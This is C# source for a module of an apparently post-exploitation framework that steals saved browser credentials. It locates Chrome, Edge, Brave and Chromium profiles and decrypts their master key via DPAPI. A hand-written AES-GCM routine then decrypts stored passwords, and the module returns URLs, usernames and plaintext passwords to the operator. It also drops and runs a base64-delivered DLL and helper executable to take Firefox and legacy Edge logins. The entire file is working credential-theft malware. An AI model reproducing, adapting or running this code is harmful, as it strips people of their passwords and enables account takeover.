using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.IO.Compression;
using System.Net;
using System.Reflection;
using System.Runtime.InteropServices;
using System.Text;
using System.Text.RegularExpressions;
using System.Threading;
using System.Security.Cryptography;
using Microsoft.Win32;

namespace Kx7Qm
{
    /// <summary>Browser credential extraction:
    /// - Chromium (Chrome/Edge/Brave/Chromium): native SQLite + DPAPI/v10 AES-GCM decrypt
    /// - Firefox / legacy Edge: optional x86 SharpWeb.dll helper (delivered on demand)</summary>
    public sealed class SharpWebModule
    {
        [StructLayout(LayoutKind.Sequential)]
        private struct DATA_BLOB
        {
            public int cbData;
            public IntPtr pbData;
        }

        [DllImport("crypt32.dll", SetLastError = true)]
        private static extern bool CryptUnprotectData(ref DATA_BLOB pDataIn, IntPtr ppszDataDescr, IntPtr pOptionalEntropy, IntPtr pvReserved, IntPtr pPromptStruct, int dwFlags, out DATA_BLOB pDataOut);
        [DllImport("kernel32.dll")]
        private static extern IntPtr LocalFree(IntPtr hMem);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
        private static extern int sqlite3_open_v2(byte[] filename, out IntPtr db, int flags, IntPtr vfs);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
        private static extern int sqlite3_prepare_v2(IntPtr db, byte[] sql, int nByte, out IntPtr stmt, IntPtr tail);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
        private static extern int sqlite3_step(IntPtr stmt);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
        private static extern IntPtr sqlite3_column_text(IntPtr stmt, int col);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
        private static extern IntPtr sqlite3_column_blob(IntPtr stmt, int col);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
        private static extern int sqlite3_column_bytes(IntPtr stmt, int col);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
        private static extern int sqlite3_finalize(IntPtr stmt);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
        private static extern int sqlite3_close(IntPtr db);
        [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
        private static extern IntPtr sqlite3_errmsg(IntPtr db);

        public object info(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o["module"] = "sharpweb";
            o["typeName"] = "SharpWebModule";
            o["methods"] = new string[] { "info", "run", "scan" };
            o["browsers"] = new string[] { "all", "chrome", "edge", "brave", "chromium", "firefox" };
            o["supported"] = Environment.OSVersion.Platform == PlatformID.Win32NT;
            o["requires"] = "Chromium needs no extra binary; Firefox/legacy Edge use SharpWeb.dll + WsSharpWeb.exe on demand";
            o["description"] = "Extract Chrome/Edge/Brave/Chromium saved logins (native DPAPI v10 AES-GCM) + Firefox/IE Edge via x86 SharpWeb host";
            return o;
        }

        public object run(IDictionary<string, object> args) { return Execute(args); }
        public object scan(IDictionary<string, object> args) { return Execute(args); }

        private static byte[] MaybeGunzip(byte[] data)
        {
            if (data == null || data.Length < 2) return data;
            if (data[0] != 0x1f || data[1] != 0x8b) return data;
            using (GZipStream gz = new GZipStream(new MemoryStream(data), CompressionMode.Decompress))
            {
                MemoryStream ms = new MemoryStream();
                byte[] buf = new byte[8192];
                int n;
                while ((n = gz.Read(buf, 0, buf.Length)) > 0) ms.Write(buf, 0, n);
                return ms.ToArray();
            }
        }

        // ---------------- DPAPI ----------------
        private static byte[] DpapiUnprotect(byte[] data)
        {
            if (data == null || data.Length == 0) return null;
            IntPtr inPtr = Marshal.AllocHGlobal(data.Length);
            try
            {
                Marshal.Copy(data, 0, inPtr, data.Length);
                DATA_BLOB din = new DATA_BLOB();
                din.cbData = data.Length;
                din.pbData = inPtr;
                DATA_BLOB dout;
                if (!CryptUnprotectData(ref din, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, IntPtr.Zero, 0, out dout))
                    return null;
                try
                {
                    if (dout.cbData <= 0 || dout.pbData == IntPtr.Zero) return new byte[0];
                    byte[] outb = new byte[dout.cbData];
                    Marshal.Copy(dout.pbData, outb, 0, dout.cbData);
                    return outb;
                }
                finally { LocalFree(dout.pbData); }
            }
            finally { Marshal.FreeHGlobal(inPtr); }
        }

        // ---------------- AES-256-GCM (pure .NET 2.0, ECB core) ----------------
        private static byte[] Xor16(byte[] a, byte[] b)
        {
            byte[] r = new byte[16];
            for (int i = 0; i < 16; i++) r[i] = (byte)(a[i] ^ b[i]);
            return r;
        }

        private static byte[] GfMul(byte[] x, byte[] y)
        {
            byte[] z = new byte[16];
            byte[] v = (byte[])y.Clone();
            for (int i = 0; i < 128; i++)
            {
                if ((x[i / 8] & (1 << (7 - (i % 8)))) != 0)
                {
                    for (int j = 0; j < 16; j++) z[j] ^= v[j];
                }
                bool lsb = (v[15] & 1) != 0;
                for (int j = 15; j > 0; j--) v[j] = (byte)((v[j] >> 1) | ((v[j - 1] & 1) << 7));
                v[0] >>= 1;
                if (lsb) v[0] ^= 0xE1;
            }
            return z;
        }

        private static byte[] AesBlock(ICryptoTransform enc, byte[] block)
        {
            byte[] outb = new byte[16];
            enc.TransformBlock(block, 0, 16, outb, 0);
            return outb;
        }

        private static bool FixedEq(byte[] a, byte[] b)
        {
            if (a == null || b == null || a.Length != b.Length) return false;
            int diff = 0;
            for (int i = 0; i < a.Length; i++) diff |= a[i] ^ b[i];
            return diff == 0;
        }

        private static byte[] AesGcmDecrypt(byte[] key, byte[] nonce, byte[] ct, byte[] tag)
        {
            if (key == null || key.Length != 16 && key.Length != 24 && key.Length != 32) return null;
            if (nonce == null || nonce.Length != 12 || tag == null || tag.Length != 16) return null;
            RijndaelManaged aes = new RijndaelManaged();
            aes.Mode = CipherMode.ECB;
            aes.Padding = PaddingMode.None;
            aes.Key = key;
            aes.BlockSize = 128;
            ICryptoTransform enc = null;
            try
            {
                enc = aes.CreateEncryptor();
                byte[] h = AesBlock(enc, new byte[16]);
                byte[] y = new byte[16];
                int pos = 0;
                while (pos < ct.Length)
                {
                    byte[] block = new byte[16];
                    int n = Math.Min(16, ct.Length - pos);
                    Buffer.BlockCopy(ct, pos, block, 0, n);
                    y = GfMul(Xor16(y, block), h);
                    pos += n;
                }
                byte[] lenBlock = new byte[16];
                ulong bits = (ulong)ct.Length * 8UL;
                for (int i = 0; i < 8; i++) lenBlock[8 + i] = (byte)(bits >> (56 - 8 * i));
                y = GfMul(Xor16(y, lenBlock), h);
                byte[] j0 = new byte[16];
                Buffer.BlockCopy(nonce, 0, j0, 0, 12);
                j0[15] = 1;
                byte[] calcTag = Xor16(y, AesBlock(enc, j0));
                if (!FixedEq(calcTag, tag)) return null;
                byte[] outb = new byte[ct.Length];
                byte[] ctr = new byte[16];
                Buffer.BlockCopy(nonce, 0, ctr, 0, 12);
                uint c = 2;
                ctr[12] = (byte)(c >> 24); ctr[13] = (byte)(c >> 16); ctr[14] = (byte)(c >> 8); ctr[15] = (byte)c;
                pos = 0;
                while (pos < ct.Length)
                {
                    byte[] ks = AesBlock(enc, ctr);
                    int n = Math.Min(16, ct.Length - pos);
                    for (int i = 0; i < n; i++) outb[pos + i] = (byte)(ct[pos + i] ^ ks[i]);
                    pos += n;
                    c++;
                    ctr[12] = (byte)(c >> 24); ctr[13] = (byte)(c >> 16); ctr[14] = (byte)(c >> 8); ctr[15] = (byte)c;
                }
                return outb;
            }
            catch (Exception) { return null; }
            finally
            {
                try { if (enc != null) enc.Dispose(); } catch (Exception) { }
                try { aes.Clear(); } catch (Exception) { }
            }
        }

        private static string PrintablePassword(byte[] pt, string url)
        {
            if (pt == null || pt.Length == 0) return "";
            // newer Chromium may prefix 32-byte SHA256(origin) before the password
            if (pt.Length > 32)
            {
                bool prefixBinary = false;
                for (int i = 0; i < 32; i++)
                {
                    if (pt[i] < 0x20 || pt[i] > 0x7E) { prefixBinary = true; break; }
                }
                bool tailText = true;
                for (int i = 32; i < pt.Length; i++)
                {
                    if (pt[i] < 0x09 || (pt[i] > 0x0D && pt[i] < 0x20)) { tailText = false; break; }
                }
                if (prefixBinary && tailText)
                {
                    byte[] tail = new byte[pt.Length - 32];
                    Buffer.BlockCopy(pt, 32, tail, 0, tail.Length);
                    return Encoding.UTF8.GetString(tail);
                }
            }
            return Encoding.UTF8.GetString(pt);
        }

        private static byte[] ReadChromiumKey(string userDataDir, out string err)
        {
            err = "";
            try
            {
                string path = Path.Combine(userDataDir, "Local State");
                if (!File.Exists(path)) { err = "Local State not found"; return null; }
                string text = File.ReadAllText(path);
                Match m = Regex.Match(text, "\"encrypted_key\"\\s*:\\s*\"([^\"]+)\"");
                if (!m.Success) { err = "Local State has no os_crypt.encrypted_key (old Chrome?)"; return null; }
                byte[] blob = Convert.FromBase64String(m.Groups[1].Value);
                if (blob.Length > 5 && blob[0] == (byte)'D' && blob[1] == (byte)'P' && blob[2] == (byte)'A' && blob[3] == (byte)'P' && blob[4] == (byte)'I')
                {
                    byte[] stripped = new byte[blob.Length - 5];
                    Buffer.BlockCopy(blob, 5, stripped, 0, stripped.Length);
                    blob = stripped;
                }
                byte[] key = DpapiUnprotect(blob);
                if (key == null || key.Length == 0) { err = "DPAPI unprotect Local State key failed (err=" + Marshal.GetLastWin32Error() + ")"; return null; }
                return key;
            }
            catch (Exception ex) { err = ex.GetType().Name + ": " + ex.Message; return null; }
        }

        private static string DecryptChromiumPassword(byte[] blob, byte[] key, out string err)
        {
            err = "";
            if (blob == null || blob.Length == 0) return "";
            try
            {
                if (blob.Length >= 3 && blob[0] == (byte)'v' && blob[1] == (byte)'1' && blob[2] == (byte)'0')
                {
                    if (key != null && blob.Length >= 3 + 12 + 16)
                    {
                        int ctLen = blob.Length - 3 - 12 - 16;
                        byte[] nonce = new byte[12];
                        byte[] ct = new byte[ctLen];
                        byte[] tag = new byte[16];
                        Buffer.BlockCopy(blob, 3, nonce, 0, 12);
                        Buffer.BlockCopy(blob, 15, ct, 0, ctLen);
                        Buffer.BlockCopy(blob, blob.Length - 16, tag, 0, 16);
                        byte[] pt = AesGcmDecrypt(key, nonce, ct, tag);
                        if (pt != null) return Encoding.UTF8.GetString(pt);
                    }
                    byte[] pt2 = DpapiUnprotect(blob);
                    if (pt2 != null) return PrintablePassword(pt2, "");
                    err = "v10 AES-GCM/DPAPI decrypt failed";
                    return "";
                }
                if (blob.Length >= 3 && blob[0] == (byte)'v' && blob[1] == (byte)'2' && blob[2] == (byte)'0')
                {
                    err = "v20 app-bound encryption (Chrome 127+; requires SYSTEM/elevation or browser context)";
                    return "";
                }
                byte[] pt3 = DpapiUnprotect(blob);
                if (pt3 != null) return PrintablePassword(pt3, "");
                err = "DPAPI decrypt failed";
                return "";
            }
            catch (Exception ex) { err = ex.GetType().Name + ": " + ex.Message; return ""; }
        }

        // ---------------- SQLite login reader ----------------
        private static string ColumnText(IntPtr stmt, int col)
        {
            IntPtr p = sqlite3_column_text(stmt, col);
            int n = sqlite3_column_bytes(stmt, col);
            if (p == IntPtr.Zero || n <= 0) return "";
            byte[] b = new byte[n];
            Marshal.Copy(p, b, 0, n);
            return Encoding.UTF8.GetString(b);
        }

        private static byte[] ColumnBlob(IntPtr stmt, int col)
        {
            IntPtr p = sqlite3_column_blob(stmt, col);
            int n = sqlite3_column_bytes(stmt, col);
            if (p == IntPtr.Zero || n <= 0) return null;
            byte[] b = new byte[n];
            Marshal.Copy(p, b, 0, n);
            return b;
        }

        private static int ReadChromiumLogins(string loginDataPath, string browser, string profile, byte[] key,
            StringBuilder sb, List<object> creds, out string err)
        {
            err = "";
            int count = 0;
            string tempDir = null;
            string dbPath = loginDataPath;
            IntPtr db = IntPtr.Zero, stmt = IntPtr.Zero;
            try
            {
                // copy db (+wal/shm) to avoid lock when browser is running
                try
                {
                    tempDir = Path.Combine(Path.GetTempPath(), "swdb_" + Guid.NewGuid().ToString("N"));
                    Directory.CreateDirectory(tempDir);
                    string copy = Path.Combine(tempDir, "Login Data");
                    File.Copy(loginDataPath, copy, true);
                    string wal = loginDataPath + "-wal";
                    if (File.Exists(wal)) File.Copy(wal, copy + "-wal", true);
                    string shm = loginDataPath + "-shm";
                    if (File.Exists(shm)) File.Copy(shm, copy + "-shm", true);
                    dbPath = copy;
                }
                catch (Exception) { dbPath = loginDataPath; }

                byte[] pathBytes = Encoding.UTF8.GetBytes(dbPath + "\0");
                int rc = sqlite3_open_v2(pathBytes, out db, 2, IntPtr.Zero); // READWRITE on temp copy
                if (rc != 0 || db == IntPtr.Zero)
                {
                    err = "sqlite3_open_v2 failed rc=" + rc;
                    return 0;
                }
                byte[] sql = Encoding.UTF8.GetBytes("SELECT origin_url, username_value, password_value FROM logins\0");
                rc = sqlite3_prepare_v2(db, sql, -1, out stmt, IntPtr.Zero);
                if (rc != 0 || stmt == IntPtr.Zero)
                {
                    err = "sqlite3_prepare_v2 failed rc=" + rc;
                    return 0;
                }
                while (true)
                {
                    rc = sqlite3_step(stmt);
                    if (rc != 100) break;
                    string url = ColumnText(stmt, 0);
                    string user = ColumnText(stmt, 1);
                    byte[] blob = ColumnBlob(stmt, 2);
                    string derr;
                    string pass = DecryptChromiumPassword(blob, key, out derr);
                    if (derr.Length > 0)
                    {
                        sb.AppendLine("  [X] " + url + " (" + user + "): " + derr);
                        continue;
                    }
                    if (pass.Length == 0) continue;
                    sb.AppendLine("--- Chromium Credential (User: " + Environment.UserName + ", Browser: " + browser + ", Profile: " + profile + ") ---");
                    sb.AppendLine("URL      : " + url);
                    sb.AppendLine("Username : " + user);
                    sb.AppendLine("Password : " + pass);
                    sb.AppendLine();
                    Dictionary<string, object> it = new Dictionary<string, object>();
                    it["browser"] = browser;
                    it["profile"] = profile;
                    it["url"] = url;
                    it["username"] = user;
                    it["password"] = pass;
                    creds.Add(it);
                    count++;
                }
                return count;
            }
            catch (Exception ex)
            {
                err = ex.GetType().Name + ": " + ex.Message;
                return count;
            }
            finally
            {
                if (stmt != IntPtr.Zero) try { sqlite3_finalize(stmt); } catch (Exception) { }
                if (db != IntPtr.Zero) try { sqlite3_close(db); } catch (Exception) { }
                if (tempDir != null)
                {
                    try { Directory.Delete(tempDir, true); } catch (Exception) { }
                }
            }
        }

        private static int ScanChromium(string filter, StringBuilder sb, List<object> creds)
        {
            int total = 0;
            string local = Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData);
            if (string.IsNullOrEmpty(local)) local = Environment.GetEnvironmentVariable("LOCALAPPDATA");
            if (string.IsNullOrEmpty(local)) local = Path.Combine(Path.Combine(Environment.GetEnvironmentVariable("USERPROFILE") ?? "", "AppData"), "Local");
            string[][] browsers = new string[][] {
                new string[] { "Chrome", Path.Combine(Path.Combine(Path.Combine(local, "Google"), "Chrome"), "User Data") },
                new string[] { "Edge", Path.Combine(Path.Combine(Path.Combine(local, "Microsoft"), "Edge"), "User Data") },
                new string[] { "Brave", Path.Combine(Path.Combine(Path.Combine(local, "BraveSoftware"), "Brave-Browser"), "User Data") },
                new string[] { "Chromium", Path.Combine(Path.Combine(local, "Chromium"), "User Data") },
            };
            for (int b = 0; b < browsers.Length; b++)
            {
                string name = browsers[b][0];
                string dir = browsers[b][1];
                if (filter.Length > 0 && !filter.Equals("all", StringComparison.OrdinalIgnoreCase)
                    && !filter.Equals("chromium", StringComparison.OrdinalIgnoreCase)
                    && !filter.Equals(name, StringComparison.OrdinalIgnoreCase))
                    continue;
                if (!Directory.Exists(dir))
                {
                    if (filter.Length > 0 && filter.Equals(name, StringComparison.OrdinalIgnoreCase))
                        sb.AppendLine("\r\n=== " + name + " (Current User) ===\r\n(未找到目录: " + dir + ")");
                    continue;
                }
                sb.AppendLine("\r\n=== " + name + " (Current User) ===");
                string kerr;
                byte[] key = ReadChromiumKey(dir, out kerr);
                if (key == null && kerr.Length > 0) sb.AppendLine("  [!] Local State key: " + kerr);
                List<string> profiles = new List<string>();
                string def = Path.Combine(dir, "Default");
                if (File.Exists(Path.Combine(def, "Login Data"))) profiles.Add(def);
                try
                {
                    string[] subs = Directory.GetDirectories(dir);
                    for (int i = 0; i < subs.Length && profiles.Count < 30; i++)
                    {
                        if (File.Exists(Path.Combine(subs[i], "Login Data")) && !profiles.Contains(subs[i])) profiles.Add(subs[i]);
                    }
                }
                catch (Exception) { }
                if (profiles.Count == 0)
                {
                    sb.AppendLine("  (未发现 Login Data)");
                    continue;
                }
                for (int p = 0; p < profiles.Count; p++)
                {
                    string profileName = Path.GetFileName(profiles[p]);
                    string loginData = Path.Combine(profiles[p], "Login Data");
                    string rerr;
                    int n = ReadChromiumLogins(loginData, name, profileName, key, sb, creds, out rerr);
                    if (rerr.Length > 0) sb.AppendLine("  [X] " + profileName + ": " + rerr);
                    total += n;
                }
            }
            return total;
        }

        private static int FindBrowserCount(string text, string marker)
        {
            int idx = text.IndexOf(marker, StringComparison.Ordinal);
            if (idx < 0) return 0;
            int count = 0;
            int pos = idx + marker.Length;
            while (true)
            {
                pos = text.IndexOf("Password :", pos, StringComparison.Ordinal);
                if (pos < 0) break;
                count++;
                pos += 10;
            }
            return count;
        }

        private static object Execute(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            StringBuilder sb = new StringBuilder();
            List<object> chromiumCreds = new List<object>();
            try
            {
                string filter = Util.StrArg(args, new string[] { "browser", "target", "mode" }, "all").Trim().ToLowerInvariant();
                if (filter.Length == 0) filter = "all";
                bool doChromium = filter == "all" || filter == "chrome" || filter == "edge" || filter == "brave" || filter == "chromium";
                bool doFirefox = filter == "all" || filter == "firefox";
                int chromiumCount = 0;
                if (doChromium)
                {
                    chromiumCount = ScanChromium(filter == "all" ? "" : filter, sb, chromiumCreds);
                }

                string dir = Path.Combine(Path.GetTempPath(), "wstmp_asm");
                if (!Directory.Exists(dir)) Directory.CreateDirectory(dir);
                string dllPath = Path.Combine(dir, "SharpWeb.dll");
                bool dllAvailable = false;
                bool dllStaged = false;
                byte[] dll = PostEx3Util.DecodeB64(args, new string[] { "sharpwebBase64", "sharpwebGzipBase64", "dllBase64", "assemblyBase64", "sharpwebBytes", "dllBytes" });
                if (dll != null && dll.Length > 0)
                {
                    dll = MaybeGunzip(dll);
                    try { File.WriteAllBytes(dllPath, dll); }
                    catch (Exception)
                    {
                        dllPath = Path.Combine(dir, "SharpWeb_" + Guid.NewGuid().ToString("N") + ".dll");
                        File.WriteAllBytes(dllPath, dll);
                    }
                    dllStaged = true;
                    dllAvailable = true;
                }
                else
                {
                    string dllFile = Util.StrArg(args, new string[] { "sharpwebFile", "dllFile", "dllPath" }, "");
                    if (dllFile.Length > 0 && File.Exists(dllFile)) { dllPath = dllFile; dllAvailable = true; }
                    else if (File.Exists(dllPath)) dllAvailable = true;
                }

                string hostOutput = "";
                string hostPath = "";
                int exitCode = 0;
                bool hostRan = false;
                if (doFirefox)
                {
                    if (!dllAvailable)
                    {
                        sb.AppendLine("\r\n=== Firefox (Current User) ===\r\n  [!] SharpWeb.dll 未下发，跳过 Firefox/旧版 Edge 读取");
                        if (!doChromium)
                        {
                            Dictionary<string, object> missing = PostEx3Util.Error("SHARPWEB_DLL_REQUIRED", "SharpWeb.dll is not staged on target; pass sharpwebBase64 (or sharpwebFile) on demand");
                            missing["module"] = "sharpweb";
                            missing["expectedPath"] = dllPath;
                            return missing;
                        }
                    }
                    else
                    {
                        byte[] host = PostEx3Util.DecodeB64(args, new string[] { "hostBase64", "sharpwebHostBase64", "wsHostBase64" });
                        if (host != null && host.Length > 0) host = MaybeGunzip(host);
                        if (host == null || host.Length == 0) host = Res.Read("WsSharpWeb.exe");
                        if (host == null || host.Length == 0)
                        {
                            sb.AppendLine("  [!] WsSharpWeb.exe 宿主缺失，跳过 Firefox/旧版 Edge 读取");
                        }
                        else
                        {
                            hostPath = Path.Combine(dir, "WsSharpWeb.exe");
                            bool needHost = true;
                            try { if (File.Exists(hostPath) && new FileInfo(hostPath).Length == host.Length) needHost = false; }
                            catch (Exception) { }
                            if (needHost)
                            {
                                try { File.WriteAllBytes(hostPath, host); }
                                catch (Exception)
                                {
                                    hostPath = Path.Combine(dir, "WsSharpWeb_" + Guid.NewGuid().ToString("N") + ".exe");
                                    File.WriteAllBytes(hostPath, host);
                                }
                            }
                            string hostMode = "firefox";
                            int timeoutMs = (int)Util.LongArg(args, new string[] { "timeout", "waitMs", "readWaitTime" }, 45000);
                            if (timeoutMs <= 0) timeoutMs = 45000;
                            if (timeoutMs > 300000) timeoutMs = 300000;
                            byte[] output;
                            string err;
                            string cmdline = Util.QuoteArg(hostPath) + " " + Util.QuoteArg(dllPath) + " " + hostMode;
                            bool ok = TokenCtx.RunCapture(cmdline, dir, timeoutMs, out exitCode, out output, out err);
                            hostRan = true;
                            if (!ok)
                            {
                                sb.AppendLine("\r\n  [!] WsSharpWeb.exe 启动失败: " + err);
                            }
                            else
                            {
                                hostOutput = Util.DecodeAuto(output);
                                int idx = hostOutput.IndexOf("=== ", StringComparison.Ordinal);
                                if (idx > 0) hostOutput = hostOutput.Substring(idx);
                                sb.Append(hostOutput);
                            }
                        }
                    }
                }

                string text = sb.ToString();
                int firefoxCount = FindBrowserCount(text, "Firefox");
                int totalCreds = chromiumCount + firefoxCount;
                o["success"] = true;
                o["module"] = "sharpweb";
                o["browserFilter"] = filter;
                o["chromiumCredentialCount"] = chromiumCount;
                o["firefoxCredentialCount"] = firefoxCount;
                o["credentialCount"] = totalCreds;
                o["credentials"] = chromiumCreds;
                if (hostPath.Length > 0) o["excuteFile"] = hostPath;
                o["host"] = "native Chromium reader + optional WsSharpWeb.exe (x86)";
                o["dllPath"] = dllAvailable ? dllPath : "";
                o["dllStaged"] = dllStaged;
                o["hostRan"] = hostRan;
                o["exitCode"] = exitCode;
                o["output"] = text;
                byte[] outBytes = Encoding.UTF8.GetBytes(text);
                o["outputBase64"] = Convert.ToBase64String(outBytes);
                if (dll != null) o["dllSize"] = dll.Length;
                if (totalCreds == 0) o["message"] = "未读取到浏览器保存的明文凭据（可能是无数据、v20 App-Bound 加密或权限不足）";
                return o;
            }
            catch (Exception ex)
            {
                return PostEx3Util.Error("SHARPWEB_ERROR", PostEx3Util.RootMessage(ex));
            }
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("sharpweb", new SharpWebModule());
        }
    }
}
